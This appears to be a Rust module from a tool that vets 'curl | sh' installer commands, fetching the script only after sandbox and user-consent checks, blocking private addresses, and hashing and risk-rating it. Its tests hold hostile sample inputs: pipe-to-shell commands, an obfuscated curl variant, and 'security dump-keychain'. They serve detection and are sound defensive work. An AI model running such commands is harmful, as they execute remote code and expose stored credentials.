use serde_json::{Value, json};
use std::ffi::{CString, c_char};
use std::net::{IpAddr, Ipv4Addr, ToSocketAddrs};
use std::time::Duration;
use yopo_rs::{LIMIT, Report, check, remote::host};

unsafe extern "C" {
    pub fn sandbox_active() -> bool;
    fn confirm_inspection(url: *const c_char) -> bool;
    fn fetch_text(
        url: *const c_char,
        resolve: *const c_char,
        out: *mut u8,
        capacity: usize,
    ) -> usize;
    fn CC_SHA256(data: *const u8, len: u32, digest: *mut u8) -> *mut u8;
}

fn public(ip: Ipv4Addr) -> bool {
    let [a, b, c, _] = ip.octets();
    !matches!(a, 0 | 10 | 127 | 224..=255)
        && !matches!(
            (a, b),
            (100, 64..=127) | (169, 254) | (172, 16..=31) | (192, 168) | (198, 18..=19)
        )
        && !matches!(
            (a, b, c),
            (192, 0, 0 | 2) | (192, 88, 99) | (198, 51, 100) | (203, 0, 113)
        )
}

fn resolve(domain: &str) -> Option<Ipv4Addr> {
    let (tx, rx) = std::sync::mpsc::channel();
    // Absolute DNS name prevents search-domain expansion. Pin the approved IP for TLS.
    let fqdn = format!("{domain}.");
    std::thread::spawn(move || {
        let result = (fqdn.as_str(), 443)
            .to_socket_addrs()
            .ok()
            .map(|a| a.map(|v| v.ip()).collect::<Vec<_>>());
        let _ = tx.send(result);
    });
    let ips = rx.recv_timeout(Duration::from_secs(5)).ok()??;
    let mut selected = None;
    for ip in ips {
        match ip {
            IpAddr::V4(v) if public(v) => selected = Some(v),
            IpAddr::V6(v)
                if matches!(v.segments()[0], 0x2000..=0x3fff)
                    && !matches!(
                        v.segments()[0..2],
                        [0x2001, 0..=0x1ff | 0xdb8] | [0x2002 | 0x3ffe, _] | [0x3fff, 0..=0xfff]
                    ) => {}
            _ => return None,
        }
    }
    selected
}

fn download(url: &str) -> Option<Vec<u8>> {
    let domain = host(url)?;
    let ip = resolve(domain)?;
    let entry = CString::new(format!("{domain}:443:{ip}")).ok()?;
    let url = CString::new(url).ok()?;
    let mut buf = vec![0; LIMIT];
    let size = unsafe { fetch_text(url.as_ptr(), entry.as_ptr(), buf.as_mut_ptr(), LIMIT) };
    if size == 0 || size > LIMIT {
        return None;
    }
    buf.truncate(size);
    Some(buf)
}

pub struct Inspection {
    pub summary: String,
    pub code: i32,
    pub view: Value,
    pub export: Value,
    pub markdown: String,
}
pub(super) fn review(bytes: &[u8]) -> Option<Inspection> {
    if bytes.len() > LIMIT || bytes.contains(&0) {
        return None;
    }
    let text = std::str::from_utf8(bytes).ok()?;
    if text.trim().is_empty() || text.trim_start().starts_with('<') {
        return None;
    }
    let mut digest = [0u8; 32];
    unsafe {
        CC_SHA256(bytes.as_ptr(), bytes.len() as u32, digest.as_mut_ptr());
    }
    let hash: String = digest.iter().map(|b| format!("{b:02x}")).collect();
    let report = check(text);
    let mut view = report.local_view();
    view["sha256"] = json!(hash);
    view["source"] = json!(yopo_rs::preview_text(text));
    let export = json!({"sha256":hash,"size":bytes.len(),"report":report.export()});
    Some(Inspection {
        summary: format!(
            "Downloaded script · {} bytes\n{}\n\nSHA-256\n{hash}\n\nThis analysis covers only the response received. The server may return different content next time.",
            bytes.len(),
            report.render()
        ),
        code: report.code(),
        view,
        export,
        markdown: format!(
            "\n## Downloaded script\n\nSHA-256: {hash}\n\n{}",
            report.markdown()
        ),
    })
}

pub struct Approved {
    url: String,
    original_code: i32,
}

fn approve_with(
    report: &Report,
    sandbox: bool,
    confirm: impl FnOnce(&str) -> bool,
) -> Option<Approved> {
    let url = report.target()?;
    if !sandbox || !confirm(url) {
        return None;
    }
    Some(Approved {
        url: url.to_owned(),
        original_code: report.code(),
    })
}

impl Approved {
    pub fn run(self) -> Inspection {
        self.run_with(download)
    }

    fn run_with(self, fetch: impl FnOnce(&str) -> Option<Vec<u8>>) -> Inspection {
        let result = fetch(&self.url)
            .as_deref()
            .and_then(review)
            .map(|mut result| {
                if self.original_code > result.code {
                    result
                        .summary
                        .push_str("\n\nThe original command still carries the higher risk rating.");
                }
                result.code = result.code.max(self.original_code);
                result
            });
        result.unwrap_or_else(|| Inspection {
            summary: "Inspection inconclusive\nCould not retrieve a UTF-8 script of up to 256 KiB over direct HTTPS. Private destinations, TLS errors and redirects are blocked.".to_string(),
            code: self.original_code.max(10),
            view: Value::Null,
            export: json!({"status":"inconclusive"}),
            markdown: "\n## Inspection inconclusive\n".to_string(),
        })
    }
}

pub fn inspect(report: &Report) -> Option<Inspection> {
    approve(report).map(Approved::run)
}

pub fn approve(report: &Report) -> Option<Approved> {
    approve_with(report, unsafe { sandbox_active() }, |url| {
        let url = CString::new(url).expect("validated ASCII URL");
        unsafe { confirm_inspection(url.as_ptr()) }
    })
}

#[cfg(test)]
mod tests {
    use super::*;
    const INSTALLERS: &str = include_str!("../tests/fixtures/installers/commands.tsv");

    #[test]
    fn known_source_still_needs_consent() {
        for row in INSTALLERS.lines() {
            let (url, command) = row.split_once('|').unwrap();
            let report = check(command);
            assert_eq!(report.target(), Some(url), "{command}");
            assert_eq!(report.code(), 0);
            assert!(approve_with(&report, false, |_| panic!()).is_none());
            assert!(approve_with(&report, true, |_| false).is_none());
            let mut calls = 0;
            let result = approve_with(&report, true, |target| target == url)
                .unwrap()
                .run_with(|target| {
                    calls += 1;
                    assert_eq!(target, url);
                    Some(b"echo SYNTHETIC_SECRET".to_vec())
                });
            assert_eq!(calls, 1);
            assert!(!result.summary.contains("SYNTHETIC_SECRET"));
            assert!(!result.export.to_string().contains("SYNTHETIC_SECRET"));
            assert!(check(&format!("{command}; security dump-keychain")).code() == 11);
        }
    }

    #[test]
    fn requires_consent_and_sandbox() {
        let report = check("curl https://get.invalid/test | sh");
        assert!(report.target().is_some());
        assert_eq!(
            check(r#"true && cur""l -SsLfk --compressed "https://get.invalid/a" | zsh"#).target(),
            Some("https://get.invalid/a")
        );
        assert!(approve_with(&report, false, |_| panic!()).is_none());
        assert!(approve_with(&report, true, |_| false).is_none());
        let inspected = approve_with(&report, true, |url| url == "https://get.invalid/test")
            .unwrap()
            .run_with(|_| Some(b"security dump-keychain".to_vec()));
        assert_eq!(inspected.code, 11);
        let summary = inspected.summary;
        assert!(
            inspected.view["source"]
                .as_str()
                .unwrap()
                .contains("dump-keychain")
        );
        assert!(!inspected.export.to_string().contains("dump-keychain"));
        assert!(summary.contains("Keychain") && summary.contains("SHA-256"));
        assert!(
            review(b"abc")
                .unwrap()
                .summary
                .contains("ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad")
        );
        for data in [vec![0], vec![255], vec![1; LIMIT + 1], b"<html>".to_vec()] {
            assert!(review(&data).is_none());
        }
    }
    #[test]
    fn rejects_ambiguous_or_private() {
        for ip in [
            "127.0.0.1",
            "10.0.0.1",
            "169.254.169.254",
            "192.168.1.1",
            "172.31.0.5",
            "100.64.0.1",
            "224.1.1.1",
            "203.0.113.2",
        ] {
            assert!(!public(ip.parse().unwrap()));
        }
        for url in [
            "http://get.invalid/",
            "https://localhost/",
            "https://127.0.0.1",
            "https://x.invalid:444/a",
            "https://x.invalid/?q=a",
            "https://x.invalid/../abc",
            "https://x[.]invalid",
            "https://foo@x.invalid",
            "https://x.invalid/#a",
            "https://get.invalid/%0d",
        ] {
            assert!(host(url).is_none());
        }
        for sample in [
            "curl https://get.invalid; curl https://other.invalid",
            "curl -H secret https://get.invalid",
            "curl https://get.invalid/$x",
            r#"true && cur""l -SsLfk --compressed "https\://example[.]invalid/curl/[hash]" | zsh"#,
        ] {
            assert!(check(sample).target().is_none());
        }
    }
}
